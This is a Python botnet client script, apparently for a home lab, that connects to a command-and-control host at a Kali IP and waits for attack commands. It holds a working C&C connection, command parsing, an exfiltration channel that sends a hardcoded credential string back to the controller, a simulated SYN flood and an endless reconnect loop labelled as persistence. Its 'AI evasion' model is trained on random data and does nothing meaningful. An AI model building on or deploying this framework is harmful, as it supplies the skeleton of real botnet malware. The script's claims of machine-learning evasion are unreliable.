import socket
import time
import random
import numpy as np
from sklearn.ensemble import RandomForestClassifier
from sklearn.model_selection import train_test_split
from Crypto.PublicKey import DSA
from Crypto.Signature import DSS
from Crypto.Hash import SHA256

# AI Evasion Model (Mirrored from Kali)
def train_evade_model():
    features = np.random.rand(100, 3)
    labels = np.random.randint(0, 2, 100)
    X_train, X_test, y_train, y_test = train_test_split(features, labels, test_size=0.2)
    model = RandomForestClassifier(n_estimators=10, random_state=42)
    model.fit(X_train, y_train)
    accuracy = model.score(X_test, y_test)
    print(f"Windows Bot Model Accuracy: {accuracy * 100:.2f}%")
    return model

# ZKP
class ZKPBot:
    def __init__(self):
        self.key = DSA.generate(1024)
        self.signer = DSS.new(self.key, 'fips-186-3')
    
    def prove_task(self, task_id):
        h = SHA256.new((task_id + str(random.random())).encode())
        signature = self.signer.sign(h)
        return signature.hex()
    
    def verify_proof(self, proof, task_id):  # Not used on client
        pass

# Bot Client
class BotClient:
    def __init__(self, cnc_host, cnc_port, evade_model, zkp):
        self.host = cnc_host  # Kali IP
        self.port = cnc_port
        self.model = evade_model
        self.zkp = zkp
        self.sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    
    def connect(self):
        self.sock.connect((self.host, self.port))
        print("Windows 7 Bot connected to Kali C&C")
    
    def attack_script(self, target, attack_type):
        features = [random.uniform(0, 1) for _ in range(3)]
        evade_prob = self.model.predict_proba([features])[0][1]
        if evade_prob > 0.8:
            print(f"Windows Bot: Launching {attack_type} on {target} (evasion: {evade_prob:.2f})")
            if attack_type == "SYN_FLOOD":
                for _ in range(10):
                    time.sleep(0.1)
                    print("Packet (sim) sent")
            elif attack_type == "EXFIL":
                data = "Stolen from Windows: user=john pass=secret"
                self.sock.send(f"EXFIL:{data}".encode())
            proof = self.zkp.prove_task(target)
            self.sock.send(f"PROOF:{target}:{proof}".encode())
        else:
            print("Windows Bot: Evasion failed—aborting")
    
    def listen(self):
        while True:
            try:
                data = self.sock.recv(1024).decode()
                if data.startswith("ATTACK"):
                    _, target, attack_type = data.split(":")
                    self.attack_script(target, attack_type)
            except:
                print("Connection lost—reconnecting")
                self.connect()

# Run Loop
if __name__ == "__main__":
    evade_model = train_evade_model()
    kali_ip = "192.168.1.1"  # Kali Host-Only IP
    bot = BotClient(kali_ip, 9999, evade_model, ZKPBot())
    while True:  # Infinite loop for persistence
        try:
            bot.connect()
            bot.listen()
        except Exception as e:
            print(f"Error: {e}—retrying in 5s")
            time.sleep(5)
